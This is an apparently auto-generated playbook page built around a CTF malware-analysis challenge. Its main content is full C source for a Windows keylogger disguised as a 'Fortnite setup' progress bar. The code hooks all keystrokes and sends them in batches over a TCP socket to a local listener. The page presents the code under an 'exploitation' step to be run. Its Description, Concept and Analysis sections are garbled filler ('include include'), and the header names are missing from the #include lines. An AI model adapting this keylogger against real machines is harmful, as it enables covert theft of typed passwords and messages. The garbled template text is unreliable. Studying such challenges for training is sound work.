# This Isnt fortnite

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-116688F8BB1BC55F`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Malware Analysis/Fortnite 2/source code/This_Isnt_fortnite.c
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Fortnite%202/source%20code/This_Isnt_fortnite.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

include  include  include  include  include

## Concept

include  include  include  include  include

## Objective

Use the documented This Isnt fortnite script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- This Isnt fortnite
- miscellaneous

## Phases

### analysis: Review the documented script

include  include  include  include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: This Isnt fortnite

Run the documented This Isnt fortnite script with challenge-specific values.

```c
#include 
#include 
#include 
#include 
#include 

HHOOK hHook;
char buffer[21];
int count = 0;

void logk(int vkCode);
void sendlog(const char *message);
LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam);
DWORD WINAPI fortnite(LPVOID lpParam);

void logk(int vkCode) {
    WCHAR keyName[2] = {0};
    BYTE keyboardState[256] = {0};
    GetKeyboardState(keyboardState);

    HKL layout = GetKeyboardLayout(0);
    int result = ToUnicode(vkCode, 0, keyboardState, keyName, 2, 0);

    if (result > 0) {
        buffer[count++] = keyName[0];
    } else {
        switch (vkCode) {
            case VK_SPACE: buffer[count++] = ' '; break;
            case VK_TAB: buffer[count++] = '\t'; break;
            case VK_RETURN: buffer[count++] = '\n'; break;
            case VK_BACK: buffer[count++] = '\b'; break;
            default: buffer[count++] = '?'; break;
        }
    }

    if (count >= 20 || strstr(buffer, "securinets") != NULL) {
        buffer[count] = '\0';

        if (strstr(buffer, "securinets") != NULL) {
            sendlog("I_Saw_What_You_Typed_There");
        } else {
            sendlog(buffer);
        }

        count = 0; 
        memset(buffer, 0, sizeof(buffer));
    }
}

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT *kbd = (KBDLLHOOKSTRUCT *)lParam;
        logk(kbd->vkCode);
    }
    return CallNextHookEx(hHook, nCode, wParam, lParam);
}

void sendlog(const char *message) {
    WSADATA wsaData;
    SOCKET sock;
    struct sockaddr_in server;

    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        printf("WSAStartup failed: %d\n", WSAGetLastError());
        return;
    }

    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCKET) {
        printf("Could not create socket! Error: %d\n", WSAGetLastError());
        WSACleanup();
        return;
    }

    server.sin_addr.s_addr = inet_addr("127.0.0.1");
    server.sin_family = AF_INET;
    server.sin_port = htons(14789);

    if (connect(sock, (struct sockaddr *)&server, sizeof(server)) < 0) {
        closesocket(sock);
        WSACleanup();
        return;
    }

    send(sock, message, strlen(message), 0);

    closesocket(sock);
    WSACleanup();
}

DWORD WINAPI fortnite(LPVOID lpParam) {
    printf("Fortnite setup:\n\n");
    int progress = 0;
    while (progress <= 100) {
        printf("\r[%-50s] %d%%", "==================================================" + (50 - progress / 2), progress);
        fflush(stdout);
        Sleep(1000);
        progress++;
    }

    printf("\nInstallation Complete!\n");
    return 0;
}

int main() {
    HANDLE hThread = CreateThread(NULL, 0, fortnite, NULL, 0, NULL);
    if (hThread == NULL) {
        printf("Failed to create installation progress thread!\n");
        return 1;
    }

    hHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
    if (!hHook) {
        printf("Failed to set hook!\n");
        return 1;
    }

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    UnhookWindowsHookEx(hHook);
    
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);

    return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Malware Analysis/Fortnite 2/source code/This_Isnt_fortnite.c`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Fortnite%202/source%20code/This_Isnt_fortnite.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
